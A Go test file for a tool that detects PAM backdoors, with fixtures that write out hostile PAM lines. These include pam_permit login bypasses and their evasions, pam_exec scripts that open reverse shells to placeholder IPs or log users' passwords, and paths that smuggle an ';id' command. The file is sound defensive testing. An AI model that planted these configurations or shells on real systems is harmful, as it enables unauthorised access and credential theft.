package pam

import (
	"bufio"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
)

// distroFS builds a fake root with the real PAM configuration of a
// distribution (testdata/<name>/etc, taken from the container images with
// openssh-server, sudo, cron and authselect installed) and its module
// directories, every module owned by a package. Like the real systems,
// /lib and /lib64 link to /usr.
func distroFS(t *testing.T, name string, ownConfig bool) *checktest.FS {
	t.Helper()
	fs := checktest.NewFS(t)
	fs.Mkdir("/usr/lib").Mkdir("/usr/lib64")
	fs.Symlink("usr/lib", "/lib")
	fs.Symlink("usr/lib64", "/lib64")
	base := filepath.Join("testdata", name)
	err := filepath.Walk(filepath.Join(base, "etc"), func(p string, info os.FileInfo, err error) error {
		if err != nil || info.IsDir() {
			return err
		}
		b, err := os.ReadFile(p)
		if err != nil {
			return err
		}
		rel, _ := filepath.Rel(base, p)
		g := "/" + filepath.ToSlash(rel)
		fs.File(g, string(b), 0o644)
		if ownConfig {
			fs.Owned(g, "pam", "")
		}
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
	for _, ln := range readLines(t, filepath.Join(base, "modules.txt")) {
		fs.File(ln, "ELF "+filepath.Base(ln), 0o755)
		fs.Owned(ln, "libpam-modules", "")
	}
	for _, ln := range readLines(t, filepath.Join(base, "links.txt")) {
		link, target, _ := strings.Cut(ln, " ")
		if _, err := os.Lstat(fs.Host(link)); err == nil {
			continue
		}
		fs.Symlink(target, link)
		fs.Owned(link, "pam", "-")
	}
	return fs
}

func readLines(t *testing.T, p string) []string {
	t.Helper()
	f, err := os.Open(p)
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()
	var out []string
	sc := bufio.NewScanner(f)
	for sc.Scan() {
		if s := strings.TrimSpace(sc.Text()); s != "" {
			out = append(out, s)
		}
	}
	return out
}

var distros = []string{"debian12", "ubuntu2404", "rocky9", "alma9"}

func TestDistroDefaults(t *testing.T) {
	for _, d := range distros {
		t.Run(d, func(t *testing.T) {
			got := checktest.Run(t, Check{}, distroFS(t, d, true).Context())
			checktest.None(t, got, check.Info)
		})
	}
}

// Generated files (pam-auth-update, authselect) are not owned by a package
// and must not even be listed; other unowned files are Info.
func TestDistroDefaultsUnownedConfig(t *testing.T) {
	for _, d := range distros {
		t.Run(d, func(t *testing.T) {
			got := checktest.Run(t, Check{}, distroFS(t, d, false).Context())
			checktest.None(t, got, check.Review)
		})
	}
	fs := distroFS(t, "debian12", false)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Info, "file:/etc/pam.d/sshd")
	checktest.NoneAbout(t, got, check.Info, "common-auth")
}

func TestNoPackageDB(t *testing.T) {
	fs := distroFS(t, "rocky9", false).NoPackageDB()
	fs.File("/usr/lib64/security/pam_backdoor.so", "ELF", 0o755)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.None(t, got, check.Info)
}

func TestModules(t *testing.T) {
	fs := distroFS(t, "debian12", true)
	ma := "/usr/lib/aarch64-linux-gnu/security/"
	// A dropped module that nothing uses yet.
	fs.File(ma+"pam_unix2.so", "ELF evil", 0o644)
	// A backdoored pam_unix.so.
	fs.File(ma+"pam_unix.so", "ELF backdoor", 0o644)
	// A module from outside the module directories, used by sshd.
	fs.File("/usr/share/.x/pam_x.so", "ELF", 0o644)
	fs.File("/etc/pam.d/sshd", "auth optional /usr/share/.x/pam_x.so\n@include common-auth\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Suspicious, "module:"+ma+"pam_unix2.so")
	if f.Evidence["used_in"] != "none" || f.Fingerprint == "" {
		t.Errorf("evidence %v fp %q", f.Evidence, f.Fingerprint)
	}
	f = checktest.Want(t, got, check.Suspicious, "module:"+ma+"pam_unix.so")
	if !strings.Contains(f.Title, "differs") || !strings.Contains(f.Evidence["used_in"], "/etc/pam.d/common-auth:17") {
		t.Errorf("title %q evidence %v", f.Title, f.Evidence)
	}
	f = checktest.Want(t, got, check.Suspicious, "module:/usr/share/.x/pam_x.so")
	if f.Evidence["outside_module_dirs"] != "yes" {
		t.Errorf("evidence %v", f.Evidence)
	}
	// The edited sshd file is listed.
	checktest.Want(t, got, check.Info, "file:/etc/pam.d/sshd")
}

func TestModuleLinks(t *testing.T) {
	fs := distroFS(t, "rocky9", true)
	fs.Symlink("pam_unix.so", "/usr/lib64/security/pam_unix_compat.so")
	fs.Symlink("/tmp/x.so", "/usr/lib64/security/pam_y.so")
	fs.File("/tmp/x.so", "ELF", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Review, "module:/usr/lib64/security/pam_unix_compat.so")
	checktest.Want(t, got, check.Suspicious, "module:/usr/lib64/security/pam_y.so")
}

func TestMissingModule(t *testing.T) {
	fs := distroFS(t, "rocky9", true)
	fs.File("/etc/pam.d/vsftpd", "auth required pam_listfile.so item=user\nauth required pam_google_authenticator.so\n-session optional pam_gnome_keyring.so\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Review, "missing:pam_google_authenticator.so")
	if f.Evidence["used_in"] != "/etc/pam.d/vsftpd:2" {
		t.Errorf("evidence %v", f.Evidence)
	}
	checktest.NoneAbout(t, got, check.Info, "gnome_keyring")
}

func TestPermit(t *testing.T) {
	cases := []struct {
		name, file, content string
		want                check.Severity // -1: no permit finding
	}{
		{"sshd sufficient", "/etc/pam.d/sshd", "auth sufficient pam_permit.so\n@include common-auth\n", check.Suspicious},
		{"common-auth done", "/etc/pam.d/common-auth", "auth [success=done default=ignore] pam_permit.so\nauth requisite pam_deny.so\n", check.Suspicious},
		{"included by su", "/etc/pam.d/my-auth", "auth sufficient pam_permit.so\n", check.Suspicious},
		{"other service", "/etc/pam.d/kiosk", "auth sufficient pam_permit.so\n", check.Review},
		{"debian prime", "/etc/pam.d/common-auth", "auth [success=1 default=ignore] pam_unix.so nullok\nauth requisite pam_deny.so\nauth required pam_permit.so\n", -1},
		{"account", "/etc/pam.d/sshd", "account sufficient pam_permit.so\n", -1},
		{"session default", "/etc/pam.d/common-session", "session [default=1] pam_permit.so\nsession requisite pam_deny.so\n", -1},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			fs := distroFS(t, "debian12", true)
			fs.File("/etc/pam.d/su", "auth sufficient pam_rootok.so\nauth include my-auth\n", 0o644)
			fs.File(c.file, c.content, 0o644)
			got := checktest.Run(t, Check{}, fs.Context())
			if c.want < 0 {
				checktest.NoneAbout(t, got, check.Review, "permit:")
				return
			}
			f := checktest.Want(t, got, c.want, "permit:"+c.file)
			if f.Evidence["line_number"] != "1" || !strings.Contains(f.Verify, c.file) {
				t.Errorf("finding %+v", f)
			}
		})
	}
}

func TestPamConf(t *testing.T) {
	fs := distroFS(t, "debian12", true)
	fs.File("/etc/pam.conf", "# old style\nsshd auth sufficient pam_permit.so\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Suspicious, "permit:/etc/pam.conf")
	if f.Evidence["service"] != "sshd" {
		t.Errorf("evidence %v", f.Evidence)
	}
}

func TestExec(t *testing.T) {
	cases := []struct {
		name, line string
		setup      func(*checktest.FS)
		want       check.Severity
	}{
		{"temp program", "auth optional pam_exec.so quiet expose_authtok /tmp/.l.sh", nil, check.Suspicious},
		{"unowned with authtok", "auth optional pam_exec.so expose_authtok /usr/local/bin/log.sh",
			func(fs *checktest.FS) { fs.File("/usr/local/bin/log.sh", "#!/bin/sh\n", 0o755) }, check.Suspicious},
		{"missing program", "session optional pam_exec.so /usr/local/bin/gone.sh", nil, check.Suspicious},
		{"admin notify script", "session optional pam_exec.so seteuid log=/var/log/login.log /usr/local/sbin/notify-login.sh",
			func(fs *checktest.FS) { fs.File("/usr/local/sbin/notify-login.sh", "#!/bin/sh\n", 0o755) }, check.Review},
		{"packaged program", "session optional pam_exec.so type=open_session /usr/bin/true",
			func(fs *checktest.FS) { fs.File("/usr/bin/true", "ELF", 0o755).Owned("/usr/bin/true", "coreutils", "") }, check.Review},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			fs := distroFS(t, "debian12", true)
			fs.File("/etc/pam.d/sshd", "@include common-auth\n"+c.line+"\n", 0o644)
			if c.setup != nil {
				c.setup(fs)
			}
			got := checktest.Run(t, Check{}, fs.Context())
			f := checktest.Want(t, got, c.want, "exec:/etc/pam.d/sshd")
			if f.Evidence["program"] == "" || f.Evidence["line_number"] != "2" {
				t.Errorf("evidence %v", f.Evidence)
			}
		})
	}
}

func TestParse(t *testing.T) {
	es := parse("/etc/pam.d/x", []byte("# c\nauth [success=1 default=ignore] pam_unix.so nullok\n-session optional pam_systemd.so\n@include common-auth\naccount \\\n  required pam_access.so [listsep=, x]\nauth substack password-auth\nbogus\n"), false)
	if len(es) != 5 {
		t.Fatalf("got %d entries: %+v", len(es), es)
	}
	if es[0].control != "[success=1 default=ignore]" || es[0].module != "pam_unix.so" || es[0].args[0] != "nullok" {
		t.Errorf("entry 0: %+v", es[0])
	}
	if !es[1].silent || es[1].typ != "session" {
		t.Errorf("entry 1: %+v", es[1])
	}
	if es[2].include != "common-auth" {
		t.Errorf("entry 2: %+v", es[2])
	}
	if es[3].line != 5 || es[3].module != "pam_access.so" || es[3].args[0] != "[listsep=, x]" {
		t.Errorf("entry 3: %+v", es[3])
	}
	if es[4].include != "password-auth" {
		t.Errorf("entry 4: %+v", es[4])
	}
	for c, want := range map[string]bool{"sufficient": true, "SUFFICIENT": true, "[success=done new_authtok_reqd=done default=ignore]": true, "[default=done]": true,
		"[success=2 default=ignore]": true, "[default=1]": true, "required": false, "[success=ok default=bad]": false, "optional": false, "[success=ok default=1]": false} {
		if successEnds(c) != want {
			t.Errorf("successEnds(%q) != %v", c, want)
		}
	}
}

func TestLinkedConfig(t *testing.T) {
	fs := distroFS(t, "rocky9", true)
	fs.File("/usr/share/vendor/pam-vendor", "auth include system-auth\n", 0o644)
	fs.Owned("/usr/share/vendor/pam-vendor", "vendor", "")
	fs.Symlink("/usr/share/vendor/pam-vendor", "/etc/pam.d/vendor")
	fs.File("/opt/x/pam-x", "auth include system-auth\n", 0o644)
	fs.Symlink("/opt/x/pam-x", "/etc/pam.d/x")
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.NoneAbout(t, got, check.Info, "/etc/pam.d/vendor")
	checktest.Want(t, got, check.Info, "file:/etc/pam.d/x")
}

// Backdoors that evade a plain "auth sufficient pam_permit.so" match.
func TestPermitEvasions(t *testing.T) {
	ma := "/usr/lib/aarch64-linux-gnu/security/"
	cases := []struct {
		name, file, content string
		setup               func(*checktest.FS)
		want                check.Severity // -1: no permit finding
	}{
		// libpam ends a line at "#", so the backslash does not join the next
		// line, which stays active.
		{"comment continuation", "/etc/pam.d/sshd", "# keep \\\nauth sufficient pam_permit.so\n@include common-auth\n", nil, check.Suspicious},
		{"jump over pam_unix and pam_deny", "/etc/pam.d/common-auth", "auth [success=2 default=ignore] pam_permit.so\nauth [success=1 default=ignore] pam_unix.so nullok\nauth requisite pam_deny.so\nauth required pam_permit.so\n", nil, check.Suspicious},
		{"upper case", "/etc/pam.d/sshd", "AUTH\tSUFFICIENT\tpam_permit.so\n", nil, check.Suspicious},
		{"crlf", "/etc/pam.d/sshd", "auth sufficient pam_permit.so\r\n@include common-auth\r\n", nil, check.Suspicious},
		{"link to pam_permit", "/etc/pam.d/sshd", "auth sufficient pam_sshkey.so\n@include common-auth\n",
			func(fs *checktest.FS) { fs.Symlink("pam_permit.so", ma+"pam_sshkey.so") }, check.Suspicious},
		{"rootok in sshd", "/etc/pam.d/sshd", "auth sufficient pam_rootok.so\n@include common-auth\n", nil, check.Suspicious},
		{"rootok in common-auth", "/etc/pam.d/common-auth", "auth sufficient pam_rootok.so\nauth [success=1 default=ignore] pam_unix.so nullok\nauth requisite pam_deny.so\nauth required pam_permit.so\n", nil, check.Suspicious},
		{"succeed_if always true", "/etc/pam.d/sshd", "auth sufficient pam_succeed_if.so uid >= 0 quiet\n@include common-auth\n", nil, check.Suspicious},
		{"succeed_if any user", "/etc/pam.d/sudo", "auth [success=done default=ignore] pam_succeed_if.so user =~ *\n@include common-auth\n", nil, check.Suspicious},
		{"failed password accepted", "/etc/pam.d/common-auth", "auth [success=1 default=1] pam_unix.so nullok\nauth requisite pam_deny.so\nauth required pam_permit.so\n", nil, check.Suspicious},
		{"auth_err ok", "/etc/pam.d/common-auth", "auth [success=done auth_err=ok default=ignore] pam_unix.so\nauth requisite pam_deny.so\n", nil, check.Suspicious},
		// Legitimate uses.
		{"rootok in su", "/etc/pam.d/su", "auth sufficient pam_rootok.so\n@include common-auth\n", nil, -1},
		{"rootok in chfn", "/etc/pam.d/chfn", "auth sufficient pam_rootok.so\n@include common-auth\n", nil, -1},
		{"gdm nopasswdlogin", "/etc/pam.d/gdm-password", "auth sufficient pam_succeed_if.so user ingroup nopasswdlogin\n@include common-auth\n", nil, -1},
		{"rhel uid", "/etc/pam.d/system-auth", "auth requisite pam_succeed_if.so uid >= 1000 quiet_success\nauth sufficient pam_unix.so\nauth required pam_deny.so\n", nil, -1},
		{"sssd", "/etc/pam.d/common-auth", "auth [success=2 default=ignore] pam_unix.so nullok\nauth [success=1 default=ignore] pam_sss.so use_first_pass\nauth requisite pam_deny.so\nauth required pam_permit.so\n", nil, -1},
		{"smartcard", "/etc/pam.d/system-auth", "auth [success=done authinfo_unavail=ignore user_unknown=ignore ignore=ignore default=die] pam_sss.so try_cert_auth\n", nil, -1},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			fs := distroFS(t, "debian12", true)
			fs.File(c.file, c.content, 0o644)
			if c.setup != nil {
				c.setup(fs)
			}
			got := checktest.Run(t, Check{}, fs.Context())
			if c.want < 0 {
				checktest.NoneAbout(t, got, check.Review, "permit:")
				return
			}
			f := checktest.Want(t, got, c.want, "permit:"+c.file)
			if f.Reason == "" || f.Verify == "" || f.Benign == "" {
				t.Errorf("incomplete finding %+v", f)
			}
		})
	}
}

// Rules pulled in from outside /etc/pam.d are read and judged.
func TestOutsideInclude(t *testing.T) {
	for _, inc := range []string{"auth include /tmp/.p", "@include ../../tmp/.p", "auth substack /tmp/.p"} {
		t.Run(inc, func(t *testing.T) {
			fs := distroFS(t, "debian12", true)
			fs.File("/etc/pam.d/sshd", inc+"\n@include common-auth\n", 0o644)
			fs.File("/tmp/.p", "auth sufficient pam_permit.so\n", 0o644)
			got := checktest.Run(t, Check{}, fs.Context())
			checktest.Want(t, got, check.Suspicious, "include:/etc/pam.d/sshd:/tmp/.p")
			checktest.Want(t, got, check.Suspicious, "permit:/tmp/.p")
		})
	}
	// A packaged vendor file included by absolute path is only Review.
	fs := distroFS(t, "debian12", true)
	fs.File("/etc/pam.d/vpn", "auth include /opt/vpn/pam.conf\n", 0o644)
	fs.Owned("/etc/pam.d/vpn", "vpn", "")
	fs.File("/opt/vpn/pam.conf", "auth required pam_unix.so\n", 0o644)
	fs.Owned("/opt/vpn/pam.conf", "vpn", "")
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Review, "include:/etc/pam.d/vpn:/opt/vpn/pam.conf")
	checktest.None(t, got, check.Suspicious)
}

// A relative module name that climbs out of the module directory loads a
// file from elsewhere; it is reported even without a package database.
func TestModuleNameEscapes(t *testing.T) {
	fs := distroFS(t, "debian12", true).NoPackageDB()
	fs.File("/tmp/x.so", "ELF", 0o644)
	fs.File("/etc/pam.d/sshd", "auth optional ../../../../../tmp/x.so\n@include common-auth\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Suspicious, "module:/tmp/x.so")
	if f.Evidence["outside_module_dirs"] != "yes" {
		t.Errorf("evidence %v", f.Evidence)
	}
}

// Padding a file past the read limit must not hide its rules.
func TestLargeFile(t *testing.T) {
	fs := distroFS(t, "debian12", true)
	pad := strings.Repeat("# padding padding padding padding padding padding\n", (maxConf/50)+10)
	fs.File("/etc/pam.d/sshd", "auth sufficient pam_permit.so\n"+pad+"@include common-auth\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Suspicious, "large:/etc/pam.d/sshd")
	checktest.Want(t, got, check.Suspicious, "permit:/etc/pam.d/sshd")
}

// PANIX's pam_exec variants and interpreter evasions.
func TestExecEvasions(t *testing.T) {
	cases := []struct {
		name, line string
		setup      func(*checktest.FS)
		want       check.Severity
	}{
		{"panix backdoor in /bin", "session optional pam_exec.so seteuid /bin/pam_exec_backdoor.sh",
			func(fs *checktest.FS) {
				fs.File("/usr/bin/pam_exec_backdoor.sh", "#!/bin/bash\nnohup setsid /bin/bash -c '/bin/bash -i >& /dev/tcp/10.0.0.1/4444 0>&1' &\n", 0o700)
				fs.Symlink("usr/bin", "/bin")
			}, check.Suspicious},
		{"panix spy in /var/log", "auth optional pam_exec.so quiet /var/log/spy.sh",
			func(fs *checktest.FS) {
				fs.File("/var/log/spy.sh", "#!/bin/sh\necho \"$(date) $PAM_USER, $(cat -)\" >> /var/log/panix.log\n", 0o700)
			}, check.Suspicious},
		{"interpreter with temp script", "session optional pam_exec.so /bin/sh /tmp/.x.sh",
			func(fs *checktest.FS) {
				fs.File("/usr/bin/sh", "ELF", 0o755).Owned("/usr/bin/sh", "dash", "")
				fs.Symlink("usr/bin", "/bin")
				fs.File("/tmp/.x.sh", "#!/bin/sh\n", 0o755)
			}, check.Suspicious},
		{"unowned script with reverse shell", "session optional pam_exec.so /usr/local/sbin/notify.sh",
			func(fs *checktest.FS) {
				fs.File("/usr/local/sbin/notify.sh", "#!/bin/sh\nbash -i >& /dev/tcp/203.0.113.1/443 0>&1\n", 0o755)
			}, check.Suspicious},
		{"inline reverse shell", "session optional pam_exec.so /usr/bin/bash -c 'bash -i >& /dev/tcp/203.0.113.1/443 0>&1'",
			func(fs *checktest.FS) { fs.File("/usr/bin/bash", "ELF", 0o755).Owned("/usr/bin/bash", "bash", "") }, check.Suspicious},
		{"admin script via interpreter", "session optional pam_exec.so /usr/bin/python3 /usr/local/lib/notify.py",
			func(fs *checktest.FS) {
				fs.File("/usr/bin/python3", "ELF", 0o755).Owned("/usr/bin/python3", "python3", "")
				fs.File("/usr/local/lib/notify.py", "#!/usr/bin/python3\nimport smtplib\n", 0o644)
			}, check.Review},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			fs := distroFS(t, "debian12", true)
			fs.File("/etc/pam.d/sshd", "@include common-auth\n"+c.line+"\n", 0o644)
			c.setup(fs)
			got := checktest.Run(t, Check{}, fs.Context())
			checktest.Want(t, got, c.want, "exec:/etc/pam.d/sshd")
		})
	}
}

// A new file cannot avoid the listing by carrying a generator's header.
func TestGeneratedHeaderOnlyForKnownNames(t *testing.T) {
	fs := distroFS(t, "debian12", false)
	fs.File("/etc/pam.d/evil", "# This file is managed by pam-auth-update\nauth optional pam_unix.so\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Info, "file:/etc/pam.d/evil")
	checktest.NoneAbout(t, got, check.Info, "file:/etc/pam.d/common-auth")
}

func FuzzParse(f *testing.F) {
	for _, s := range []string{
		"auth [success=1 default=ignore] pam_unix.so nullok\n",
		"@include common-auth\n-session optional pam_systemd.so\n",
		"account \\\n required pam_access.so [listsep=, x]\n",
		"sshd auth sufficient pam_permit.so\n",
		"[\\]\n# \\\nauth\n",
	} {
		f.Add(s, false)
		f.Add(s, true)
	}
	f.Fuzz(func(t *testing.T, s string, conf bool) {
		for _, e := range parse("/etc/pam.d/x", []byte(s), conf) {
			_ = successEnds(e.control)
			_ = failureAccepted(e.control)
			_ = alwaysTrue(e.args)
			execProgram(e.args)
		}
	})
}

// authselect's sssd profile links switchable-auth into /etc/authselect.
func TestAuthselectSwitchable(t *testing.T) {
	fs := distroFS(t, "rocky9", true)
	fs.File("/etc/authselect/switchable-auth", "# Generated by authselect on Wed Dec  9 14:38:33 2026\n# Do not modify this file manually.\n\nauth required pam_env.so\nauth sufficient pam_unix.so\nauth required pam_deny.so\n", 0o644)
	fs.Symlink("/etc/authselect/switchable-auth", "/etc/pam.d/switchable-auth")
	fs.File("/etc/authselect/custom-x", "# Generated by authselect\nauth required pam_unix.so\n", 0o644)
	fs.Symlink("/etc/authselect/custom-x", "/etc/pam.d/custom-x")
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.None(t, got, check.Info)
}

// Paths an intruder chooses (module, pam_exec program, a pam.d file name) are
// shell-quoted in Verify commands.
func TestVerifyQuoted(t *testing.T) {
	fs := distroFS(t, "debian12", true)
	mod := "/usr/share/x;id/pam_x.so"
	prog := "/tmp/a;id/l.sh"
	file := "/etc/pam.d/x;id"
	fs.File(mod, "ELF", 0o644)
	fs.File(prog, "#!/bin/sh\n", 0o755)
	fs.File("/etc/pam.d/sshd", "auth optional "+mod+"\nauth optional pam_exec.so expose_authtok "+prog+"\n@include common-auth\n", 0o644)
	fs.File(file, "auth sufficient pam_permit.so\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	for _, v := range []string{mod, prog, file} {
		if checktest.VerifyQuoted(t, got, v) == 0 {
			t.Errorf("no Verify command shows %q:\n%s", v, checktest.Dump(got))
		}
	}
}
